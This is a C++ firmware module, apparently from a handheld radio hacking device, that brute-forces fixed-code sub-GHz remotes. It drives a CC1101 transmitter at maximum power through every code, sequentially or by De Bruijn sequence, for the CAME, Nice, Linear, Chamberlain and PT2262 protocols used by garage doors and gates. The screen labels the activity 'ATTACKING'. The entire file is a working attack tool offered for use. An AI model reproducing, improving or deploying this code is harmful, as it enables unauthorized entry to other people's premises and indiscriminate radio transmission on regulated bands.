// ===========================================================================
// HailCat SubBrute - split out of subghz_attacks.cpp (Stage 4).
// Body is verbatim, including the namespace wrapper.
#include "subghz/subghz_common.h"
#include "subghz_attacks.h"
#include "shared.h"
#include "touch_buttons.h"
#include "utils.h"
#include "spi_manager.h"
#include "icon.h"
#include "skull_bg.h"
#include <EEPROM.h>
#include <arduinoFFT.h>

// ===========================================================================

// ═══════════════════════════════════════════════════════════════════════════
// SUBGHZ BRUTE FORCE IMPLEMENTATION
// ═══════════════════════════════════════════════════════════════════════════

namespace SubBrute {

// ═══════════════════════════════════════════════════════════════════════════
// ICON BAR CONFIGURATION
// ═══════════════════════════════════════════════════════════════════════════
#define SB_ICON_SIZE 16
#define SB_ICON_NUM 5
static int sbIconX[SB_ICON_NUM] = {SCALE_X(50), SCALE_X(90), SCALE_X(130), SCALE_X(170), 10};
static const unsigned char* sbIcons[SB_ICON_NUM] = {
    bitmap_icon_power,             // 0: Start/Stop
    bitmap_icon_sort_down_minus,   // 1: Prev protocol
    bitmap_icon_sort_up_plus,      // 2: Next protocol
    bitmap_icon_random,            // 3: Toggle De Bruijn
    bitmap_icon_go_back            // 4: Back
};

static void drawIconBar() {
    tft.drawLine(0, ICON_BAR_TOP, SCREEN_WIDTH, ICON_BAR_TOP, HALEHOUND_MAGENTA);
    tft.fillRect(0, ICON_BAR_Y, SCREEN_WIDTH, ICON_BAR_H, HALEHOUND_DARK);
    for (int i = 0; i < SB_ICON_NUM; i++) {
        tft.drawBitmap(sbIconX[i], ICON_BAR_Y, sbIcons[i], SB_ICON_SIZE, SB_ICON_SIZE, HALEHOUND_MAGENTA);
    }
    tft.drawLine(0, ICON_BAR_BOTTOM, SCREEN_WIDTH, ICON_BAR_BOTTOM, HALEHOUND_HOTPINK);
}

// ═══════════════════════════════════════════════════════════════════════════
// PROTOCOL DEFINITIONS - 21 protocols covering ALL SubGHz frequencies
// 3 repetitions for stronger signal while maintaining touch responsiveness
// ═══════════════════════════════════════════════════════════════════════════
struct ProtocolDef {
    const char* name;
    uint32_t frequency;     // Hz
    uint8_t bitLength;
    uint16_t shortPulse;    // T
    uint16_t longPulse;     // 2T or 3T
    uint16_t pilotHigh;
    uint16_t pilotLow;
    uint16_t interCodeDelay;
    uint8_t repetitions;
};

// 1 rep for responsive touch - brute force sends ALL codes anyway
static const ProtocolDef protocols[PROTO_COUNT] = {
    // CAME 12-bit: T=320us
    {"CAME 433",   433920000, 12, 320, 640, 320, 9600, 100, 1},
    {"CAME 315",   315000000, 12, 320, 640, 320, 9600, 100, 1},
    // Nice FLO 12-bit: T=700us
    {"NICE 433",   433920000, 12, 700, 1400, 700, 25200, 100, 1},
    {"NICE 315",   315000000, 12, 700, 1400, 700, 25200, 100, 1},
    // Linear 10-bit: T=500us
    {"LINEAR 300", 300000000, 10, 500, 1000, 500, 18000, 100, 1},
    {"LINEAR 310", 310000000, 10, 500, 1000, 500, 18000, 100, 1},
    // Chamberlain 9-bit: T=500us
    {"CHAMBERLN",  300000000,  9, 500, 1500, 500, 39000, 100, 1},
    // PT2262/EV1527 12-bit: T=350us - covers ALL common frequencies
    {"PT2262 300", 300000000, 12, 350, 1050, 350, 10850, 100, 1},
    {"PT2262 303", 303875000, 12, 350, 1050, 350, 10850, 100, 1},
    {"PT2262 304", 304250000, 12, 350, 1050, 350, 10850, 100, 1},
    {"PT2262 310", 310000000, 12, 350, 1050, 350, 10850, 100, 1},
    {"PT2262 315", 315000000, 12, 350, 1050, 350, 10850, 100, 1},
    {"PT2262 318", 318000000, 12, 350, 1050, 350, 10850, 100, 1},
    {"PT2262 390", 390000000, 12, 350, 1050, 350, 10850, 100, 1},
    {"PT2262 418", 418000000, 12, 350, 1050, 350, 10850, 100, 1},
    {"PT2262 433", 433920000, 12, 350, 1050, 350, 10850, 100, 1},
    {"PT2262 434", 434420000, 12, 350, 1050, 350, 10850, 100, 1},
    {"PT2262 438", 438900000, 12, 350, 1050, 350, 10850, 100, 1},
    {"PT2262 868", 868350000, 12, 350, 1050, 350, 10850, 100, 1},
    {"PT2262 915", 915000000, 12, 350, 1050, 350, 10850, 100, 1}
};

// ═══════════════════════════════════════════════════════════════════════════
// SIMPLE TX INDICATOR - No complex animation, just shows activity
// ═══════════════════════════════════════════════════════════════════════════
#define EQ_Y            SCALE_Y(200)  // Where the TX indicator area starts

static unsigned long lastEqUpdate = 0;
static int txPulse = 0;

static void drawEqualizer() {
    // Simple TX activity bar at bottom
    tft.fillRect(10, EQ_Y, CONTENT_INNER_W, 20, HALEHOUND_BLACK);
    tft.drawRoundRect(10, EQ_Y, CONTENT_INNER_W, 20, 4, HALEHOUND_MAGENTA);

    if (txPulse > 0) {
        int barW = min(txPulse * 2, CONTENT_INNER_W - 4);
        for (int i = 0; i < barW; i++) {
            float ratio = (float)i / (float)(CONTENT_INNER_W - 4);
            // Inline gradient: cyan to hot pink
            uint8_t r = (uint8_t)(ratio * 255);
            uint8_t g = 255 - (uint8_t)(ratio * (255 - 28));
            uint8_t b = 255 - (uint8_t)(ratio * (255 - 132));
            uint16_t color = tft.color565(r, g, b);
            tft.drawFastVLine(12 + i, EQ_Y + 2, 16, color);
        }
    }
}

static void updateEqualizer() {
    if (millis() - lastEqUpdate < 50) return;
    lastEqUpdate = millis();

    // Decay
    if (txPulse > 0) txPulse -= 5;
    if (txPulse < 0) txPulse = 0;

    drawEqualizer();
}

static void pulseEqualizer(int intensity) {
    txPulse = min(txPulse + intensity, 108);
}

// State variables
static bool initialized = false;
static bool exitRequested = false;
static bool running = false;
static bool paused = false;
static bool useDeBruijn = true;
static int currentProtocol = PROTO_CAME_433;
static uint32_t currentCode = 0;
static uint32_t startCode = 0;
static uint32_t endCode = 0;
static uint32_t deBruijnBit = 0;
static uint32_t deBruijnLength = 0;
static unsigned long startTime = 0;
static unsigned long lastDisplayUpdate = 0;
static unsigned long lastDebounce = 0;
#define DEBOUNCE_MS 200

// De Bruijn generator state
static uint8_t* deBruijnA = nullptr;
static int deBruijnN = 0;
static int deBruijnT = 0;
static int deBruijnP = 0;
static int deBruijnOutputIdx = 0;
static bool deBruijnHasMore = true;

// RCSwitch for transmission
static RCSwitch bruteSwitch;

// Initialize De Bruijn generator
static void initDeBruijn(int n) {
    if (deBruijnA) {
        delete[] deBruijnA;
        deBruijnA = nullptr;
    }
    deBruijnN = n;
    deBruijnA = new (std::nothrow) uint8_t[n + 1]();

    if (deBruijnA == nullptr) {
        deBruijnHasMore = false;
        return;
    }

    deBruijnT = 1;
    deBruijnP = 1;
    deBruijnOutputIdx = 1;
    deBruijnHasMore = true;
    deBruijnLength = (1UL << n);
    deBruijnBit = 0;
}

static void cleanupDeBruijn() {
    if (deBruijnA) {
        delete[] deBruijnA;
        deBruijnA = nullptr;
    }
    deBruijnHasMore = false;
}

static int nextDeBruijnBit() {
    while (deBruijnHasMore) {
        if (deBruijnT > deBruijnN) {
            if (deBruijnN % deBruijnP == 0) {
                if (deBruijnOutputIdx <= deBruijnP) {
                    return deBruijnA[deBruijnOutputIdx++];
                }
                deBruijnOutputIdx = 1;
            }
            do {
                deBruijnT--;
                if (deBruijnT == 0) {
                    deBruijnHasMore = false;
                    return -1;
                }
            } while (deBruijnA[deBruijnT] == 1);

            deBruijnA[deBruijnT]++;
            deBruijnP = deBruijnT;
            deBruijnT++;
        } else {
            deBruijnA[deBruijnT] = deBruijnA[deBruijnT - deBruijnP];
            deBruijnT++;
        }
    }
    return -1;
}

// ═══════════════════════════════════════════════════════════════════════════
// PROTOKILL-STYLE UI - Big fonts, gradients, animated status
// ═══════════════════════════════════════════════════════════════════════════

// Helper to draw centered FreeFont text
static void drawCenteredFreeFont(int y, const char* text, uint16_t color, const GFXfont* font) {
    tft.setFreeFont(font);
    tft.setTextColor(color, TFT_BLACK);
    int w = tft.textWidth(text);
    int x = (SCREEN_WIDTH - w) / 2;
    if (x < 0) x = 0;
    tft.setCursor(x, y);
    tft.print(text);
    tft.setFreeFont(NULL);
}

// Generate gradient color from cyan to hot pink
static uint16_t getGradientColor(float ratio) {
    uint8_t r = (uint8_t)(ratio * 255);
    uint8_t g = 255 - (uint8_t)(ratio * (255 - 28));
    uint8_t b = 255 - (uint8_t)(ratio * (255 - 132));
    return tft.color565(r, g, b);
}

// Draw gradient progress bar
static void drawGradientProgressBar(int x, int y, int w, int h, float progress) {
    // Border
    tft.drawRoundRect(x - 1, y - 1, w + 2, h + 2, 3, HALEHOUND_MAGENTA);

    // Background
    tft.fillRoundRect(x, y, w, h, 2, HALEHOUND_DARK);

    // Fill with gradient
    int fillW = (int)(progress * w / 100.0);
    if (fillW > 0) {
        for (int i = 0; i < fillW; i++) {
            float ratio = (float)i / (float)w;
            uint16_t color = getGradientColor(ratio);
            tft.drawFastVLine(x + i, y + 1, h - 2, color);
        }
    }

    // Percentage text
    tft.setTextColor(HALEHOUND_BRIGHT, TFT_BLACK);
    tft.setTextSize(1);
    char buf[8];
    snprintf(buf, sizeof(buf), "%.1f%%", progress);
    int tw = strlen(buf) * 6;
    tft.setCursor(x + (w - tw) / 2, y + (h - 8) / 2);
    tft.print(buf);
}

static void drawMainUI() {
    const ProtocolDef& proto = protocols[currentProtocol];

    // Clear main area (below icon bar, above equalizer)
    tft.fillRect(0, CONTENT_Y_START, SCREEN_WIDTH, EQ_Y - CONTENT_Y_START, TFT_BLACK);

    // Glitch title - chromatic aberration effect
    drawGlitchText(SCALE_Y(55), "BRUTE FORCE", &Nosifer_Regular10pt7b);
    tft.drawLine(0, SCALE_Y(58), SCREEN_WIDTH, SCALE_Y(58), HALEHOUND_HOTPINK);

    // Protocol frame with rounded corners
    tft.drawRoundRect(10, SCALE_Y(60), CONTENT_INNER_W, SCALE_Y(55), 8, HALEHOUND_VIOLET);
    tft.drawRoundRect(11, SCALE_Y(61), CONTENT_INNER_W - 2, SCALE_Y(53), 7, HALEHOUND_GUNMETAL);

    // Protocol name - big and centered
    tft.fillRect(15, SCALE_Y(65), CONTENT_INNER_W - 10, SCALE_Y(22), TFT_BLACK);
    drawCenteredFreeFont(SCALE_Y(84), proto.name, HALEHOUND_MAGENTA, &FreeMonoBold12pt7b);

    // Frequency below protocol name
    char freqBuf[16];
    snprintf(freqBuf, sizeof(freqBuf), "%.3f MHz", proto.frequency / 1000000.0);
    tft.fillRect(15, SCALE_Y(90), CONTENT_INNER_W - 10, SCALE_Y(20), TFT_BLACK);
    drawCenteredFreeFont(SCALE_Y(105), freqBuf, HALEHOUND_BRIGHT, &FreeMono9pt7b);

    // Mode indicator
    tft.setFreeFont(NULL);
    tft.setTextSize(1);
    tft.setCursor(15, SCALE_Y(120));
    tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
    tft.print("Mode: ");
    tft.setTextColor(HALEHOUND_HOTPINK, TFT_BLACK);
    tft.print(useDeBruijn ? "DE BRUIJN" : "SEQUENTIAL");

    // Bits info
    tft.setCursor(SCALE_X(140), SCALE_Y(120));
    tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
    tft.print("Bits: ");
    tft.setTextColor(HALEHOUND_BRIGHT, TFT_BLACK);
    tft.print(proto.bitLength);
}

static void updateDisplay() {
    if (millis() - lastDisplayUpdate < 100) return;
    lastDisplayUpdate = millis();

    const ProtocolDef& proto = protocols[currentProtocol];

    // Calculate progress
    float progress = 0;
    if (running) {
        uint32_t total = endCode - startCode + 1;
        uint32_t done = currentCode - startCode;
        progress = (total > 0) ? (done * 100.0 / total) : 0;
    }

    // Status area (below protocol frame)
    tft.fillRect(0, SCALE_Y(135), SCREEN_WIDTH, SCALE_Y(60), TFT_BLACK);

    // Status text with pulsing effect when attacking
    static bool statusBlink = false;
    statusBlink = !statusBlink;

    if (running) {
        if (paused) {
            drawCenteredFreeFont(SCALE_Y(155), "PAUSED", HALEHOUND_VIOLET, &FreeMonoBold12pt7b);
        } else {
            uint16_t statusColor = statusBlink ? HALEHOUND_HOTPINK : tft.color565(200, 50, 100);
            drawCenteredFreeFont(SCALE_Y(155), "ATTACKING", statusColor, &FreeMonoBold12pt7b);
        }

        // Progress bar
        drawGradientProgressBar(15, SCALE_Y(165), CONTENT_INNER_W - 10, 16, progress);

        // Stats line
        tft.setFreeFont(NULL);
        tft.setTextSize(1);
        tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
        tft.setCursor(15, SCALE_Y(185));
        tft.printf("Code: %lu/%lu", currentCode, endCode);

        // Time elapsed
        unsigned long elapsed = (millis() - startTime) / 1000;
        tft.setCursor(SCALE_X(160), SCALE_Y(185));
        tft.printf("Time: %lu:%02lu", elapsed / 60, elapsed % 60);

    } else {
        drawCenteredFreeFont(SCALE_Y(155), "READY", HALEHOUND_BRIGHT, &FreeMonoBold12pt7b);
        tft.setFreeFont(NULL);
        tft.setTextSize(1);
        tft.setTextColor(HALEHOUND_VIOLET, TFT_BLACK);
        tft.setCursor(SCALE_X(55), SCALE_Y(175));
        tft.print("TAP TO START ATTACK");
    }
    // Equalizer is updated in main loop()
}

// Transmit a complete code using RCSwitch
static void transmitCode(uint32_t code, const ProtocolDef& proto) {
    bruteSwitch.setProtocol(1);
    bruteSwitch.setPulseLength(proto.shortPulse);

    for (int rep = 0; rep < proto.repetitions; rep++) {
        bruteSwitch.send(code, proto.bitLength);
        delayMicroseconds(proto.interCodeDelay);
        if (!running) break;
        yield();
    }
}

// Run sequential brute force
static void runSequentialBrute(const ProtocolDef& proto) {
    ELECHOUSE_cc1101.setModulation(2);
    ELECHOUSE_cc1101.setMHZ(proto.frequency / 1000000.0);
    ELECHOUSE_cc1101.setPA(12);
    cc1101PaSetTx();

    bruteSwitch.enableTransmit(CC1101_GDO0);

    while (currentCode <= endCode && running) {
        if (paused) {
            delay(50);
            touchButtonsUpdate();
            if (buttonPressed(BTN_DOWN)) {
                paused = false;
                delay(200);
            }
            // BOOT button or back tap to stop
            if (IS_BOOT_PRESSED() || isBackButtonTapped()) {
                running = false;
                break;
            }
            continue;
        }

        transmitCode(currentCode, proto);
        currentCode++;

        // HARD STOP - BOOT button
        if (IS_BOOT_PRESSED()) {
            running = false;
            break;
        }

        // Touch stop - check every iteration
        if (isBackButtonTapped()) {
            running = false;
            break;
        }

        // Update display every 32 codes
        if ((currentCode & 0x1F) == 0) {
            updateDisplay();
            yield();
        }
    }

    bruteSwitch.disableTransmit();
    cc1101PaSetIdle();
}

// Run De Bruijn optimized brute force
static void runDeBruijnBrute(const ProtocolDef& proto) {
    ELECHOUSE_cc1101.setModulation(2);
    ELECHOUSE_cc1101.setMHZ(proto.frequency / 1000000.0);
    ELECHOUSE_cc1101.setPA(12);
    cc1101PaSetTx();

    bruteSwitch.enableTransmit(CC1101_GDO0);

    initDeBruijn(proto.bitLength);
    if (!deBruijnHasMore) {
        cc1101PaSetIdle();
        return;
    }

    int bit;
    uint32_t currentWord = 0;
    int bitsCollected = 0;

    while ((bit = nextDeBruijnBit()) >= 0 && running) {
        if (paused) {
            delay(50);
            touchButtonsUpdate();
            if (buttonPressed(BTN_DOWN)) {
                paused = false;
                delay(200);
            }
            // BOOT button or back tap to stop
            if (IS_BOOT_PRESSED() || isBackButtonTapped()) {
                running = false;
                break;
            }
            continue;
        }

        // Build up bits into code words
        currentWord = ((currentWord << 1) | bit) & ((1UL << proto.bitLength) - 1);
        bitsCollected++;
        deBruijnBit++;

        // Once we have enough bits, transmit the code
        if (bitsCollected >= proto.bitLength) {
            transmitCode(currentWord, proto);

            // HARD STOP - BOOT button
            if (IS_BOOT_PRESSED()) {
                running = false;
                break;
            }

            // Touch stop
            if (isBackButtonTapped()) {
                running = false;
                break;
            }

            // Update display every 32 codes
            if ((deBruijnBit & 0x1F) == 0) {
                updateDisplay();
                yield();
            }
        }
    }

    cleanupDeBruijn();
    bruteSwitch.disableTransmit();
    cc1101PaSetIdle();
}

void setup() {
    if (initialized) return;

    #if CYD_DEBUG
    Serial.println("[BRUTE] Initializing SubGHz Brute Force...");
    #endif

    // Initialize TX indicator
    txPulse = 0;

    tft.fillScreen(HALEHOUND_BLACK);
    drawStatusBar();
    drawIconBar();

    // Deselect other SPI devices
    pinMode(NRF24_CSN, OUTPUT);
    digitalWrite(NRF24_CSN, HIGH);
    pinMode(SD_CS, OUTPUT);
    digitalWrite(SD_CS, HIGH);

    // Reset SPI bus so ELECHOUSE can configure fresh
    SPI.end();
    delay(5);

    // Safe check — ELECHOUSE has blocking MISO loops that freeze with no CC1101
    if (!cc1101SafeCheck()) {
        #if CYD_DEBUG
        Serial.println("[BRUTE] CC1101 not detected (safe check)");
        #endif
        return;
    }

    // Configure CC1101 SPI and GDO pins
    ELECHOUSE_cc1101.setSpiPin(RADIO_SPI_SCK, RADIO_SPI_MISO, RADIO_SPI_MOSI, CC1101_CS);
    ELECHOUSE_cc1101.setGDO(CC1101_GDO0, CC1101_GDO2);

    // Initialize CC1101
    if (ELECHOUSE_cc1101.getCC1101()) {
        ELECHOUSE_cc1101.Init();
        ELECHOUSE_cc1101.setModulation(2);
        ELECHOUSE_cc1101.setMHZ(protocols[currentProtocol].frequency / 1000000.0);
        ELECHOUSE_cc1101.setPA(12);  // Max power

        #if CYD_DEBUG
        Serial.println("[BRUTE] CC1101 initialized at max power");
        #endif
    } else {
        #if CYD_DEBUG
        Serial.println("[BRUTE] CC1101 not found!");
        #endif
        tft.setTextColor(TFT_RED);
        tft.setCursor(10, 100);
        tft.print("ERROR: CC1101 not found!");
        delay(2000);
    }

    // Reset state
    running = false;
    paused = false;
    currentCode = 0;
    exitRequested = false;

    cleanupDeBruijn();

    // Draw the new ProtoKill-style UI
    drawMainUI();
    drawEqualizer();
    updateDisplay();

    initialized = true;
}

void loop() {
    if (!initialized) return;

    // ═══════════════════════════════════════════════════════════════════════
    // TOUCH HANDLING - Match actual icon positions
    // Icons: Back=10, Power=50, Down=90, Up=130, Random=170
    // ═══════════════════════════════════════════════════════════════════════
    touchButtonsUpdate();

    uint16_t tx, ty;
    if (getTouchPoint(&tx, &ty)) {
        // Icon bar area
        if (ty >= ICON_BAR_TOUCH_TOP && ty <= ICON_BAR_TOUCH_BOTTOM) {
            // Back icon (x=10, zone 0-35)
            if (tx < 35) {
                running = false;
                stopAttack();
                exitRequested = true;
                return;
            }
            // Power/Toggle icon (x=50, zone 35-75)
            if (tx >= 35 && tx < 75) {
                if (running) {
                    stopAttack();
                } else {
                    startAttack();
                }
                waitForTouchRelease();
            }
            // Down/Prev protocol (x=90, zone 75-115)
            if (tx >= 75 && tx < 115 && !running) {
                prevProtocol();
                waitForTouchRelease();
            }
            // Up/Next protocol (x=130, zone 115-155)
            if (tx >= 115 && tx < 155 && !running) {
                nextProtocol();
                waitForTouchRelease();
            }
            // Random/Toggle De Bruijn (x=170, zone 155+)
            if (tx >= 155 && !running) {
                toggleDeBruijn();
                waitForTouchRelease();
            }
        }
        // Center screen tap = toggle attack
        if (ty > 60 && ty < 160) {
            if (running) {
                stopAttack();
            } else {
                startAttack();
            }
            waitForTouchRelease();
        }
    }

    // Hardware button handling
    if (buttonPressed(BTN_BACK) || buttonPressed(BTN_BOOT)) {
        running = false;
        stopAttack();
        exitRequested = true;
        return;
    }

    if (buttonPressed(BTN_LEFT) && !running) {
        prevProtocol();
    }
    if (buttonPressed(BTN_RIGHT) && !running) {
        nextProtocol();
    }
    if (buttonPressed(BTN_UP) && !running) {
        toggleDeBruijn();
    }
    if (buttonPressed(BTN_SELECT)) {
        if (running) stopAttack();
        else startAttack();
    }

    // ═══════════════════════════════════════════════════════════════════════
    // ATTACK LOGIC - one code per loop, fast return to touch handling
    // ═══════════════════════════════════════════════════════════════════════
    if (running && !paused) {
        const ProtocolDef& proto = protocols[currentProtocol];

        // Pulse equalizer BEFORE transmit so it shows activity
        pulseEqualizer(40);

        transmitCode(currentCode, proto);

        // *** CRITICAL: Check touch IMMEDIATELY after transmit ***
        uint16_t tx2, ty2;
        if (getTouchPoint(&tx2, &ty2)) {
            stopAttack();
            waitForTouchRelease();
            return;
        }

        if (!running) return;

        currentCode++;

        if (currentCode > endCode) {
            stopAttack();
        }

        // Update status display every 32 codes
        if ((currentCode & 0x1F) == 0) {
            updateDisplay();
        }
    }

    // Update TX indicator
    updateEqualizer();
}

void startAttack() {
    if (running) return;

    const ProtocolDef& proto = protocols[currentProtocol];

    // Initialize state
    startCode = 0;
    endCode = (1UL << proto.bitLength) - 1;
    currentCode = startCode;
    startTime = millis();
    running = true;
    paused = false;

    // Configure CC1101 for TX
    ELECHOUSE_cc1101.setModulation(2);  // ASK/OOK
    ELECHOUSE_cc1101.setMHZ(proto.frequency / 1000000.0);
    ELECHOUSE_cc1101.setPA(12);  // Max power
    cc1101PaSetTx();

    // Enable RCSwitch TX
    bruteSwitch.enableTransmit(CC1101_GDO0);

    #if CYD_DEBUG
    Serial.println("[BRUTE] Starting: " + String(proto.name) + " @ " +
                   String(proto.frequency / 1000000.0, 2) + " MHz");
    #endif

    updateDisplay();
    // Attack runs in loop() - non-blocking!
}

void stopAttack() {
    running = false;
    paused = false;

    // Cleanup TX
    bruteSwitch.disableTransmit();
    cc1101PaSetIdle();

    #if CYD_DEBUG
    Serial.println("[BRUTE] Stopped at code " + String(currentCode));
    #endif

    updateDisplay();
}

void togglePause() {
    if (running) {
        paused = !paused;
        updateDisplay();
    }
}

bool isRunning() {
    return running;
}

bool isPaused() {
    return paused;
}

void setProtocol(int proto) {
    if (proto >= 0 && proto < PROTO_COUNT) {
        currentProtocol = proto;
        ELECHOUSE_cc1101.setMHZ(protocols[currentProtocol].frequency / 1000000.0);
        updateDisplay();
    }
}

int getProtocol() {
    return currentProtocol;
}

void nextProtocol() {
    currentProtocol = (currentProtocol + 1) % PROTO_COUNT;
    ELECHOUSE_cc1101.setMHZ(protocols[currentProtocol].frequency / 1000000.0);
    drawMainUI();  // Redraw protocol frame
    updateDisplay();
}

void prevProtocol() {
    currentProtocol = (currentProtocol - 1 + PROTO_COUNT) % PROTO_COUNT;
    ELECHOUSE_cc1101.setMHZ(protocols[currentProtocol].frequency / 1000000.0);
    drawMainUI();  // Redraw protocol frame
    updateDisplay();
}

const char* getProtocolName(int proto) {
    if (proto >= 0 && proto < PROTO_COUNT) {
        return protocols[proto].name;
    }
    return "Unknown";
}

void toggleDeBruijn() {
    useDeBruijn = !useDeBruijn;

    #if CYD_DEBUG
    Serial.println("[BRUTE] Mode: " + String(useDeBruijn ? "De Bruijn" : "Sequential"));
    #endif

    drawMainUI();  // Redraw to show mode change
    updateDisplay();
}

bool isDeBruijn() {
    return useDeBruijn;
}

float getProgress() {
    const ProtocolDef& proto = protocols[currentProtocol];

    if (useDeBruijn && running) {
        uint32_t totalBits = deBruijnLength + proto.bitLength - 1;
        return (totalBits > 0) ? (deBruijnBit * 100.0 / totalBits) : 0;
    } else if (running) {
        uint32_t total = endCode - startCode + 1;
        uint32_t done = currentCode - startCode;
        return (total > 0) ? (done * 100.0 / total) : 0;
    }
    return 0;
}

uint32_t getCurrentCode() {
    return currentCode;
}

uint32_t getMaxCode() {
    return (1UL << protocols[currentProtocol].bitLength) - 1;
}

bool isExitRequested() {
    return exitRequested;
}

void cleanup() {
    if (running) {
        stopAttack();
    }
    cleanupDeBruijn();
    cc1101PaSetIdle();
    spiDeselect();

    initialized = false;
    exitRequested = false;

    #if CYD_DEBUG
    Serial.println("[BRUTE] Cleanup complete");
    #endif
}

}  // namespace SubBrute
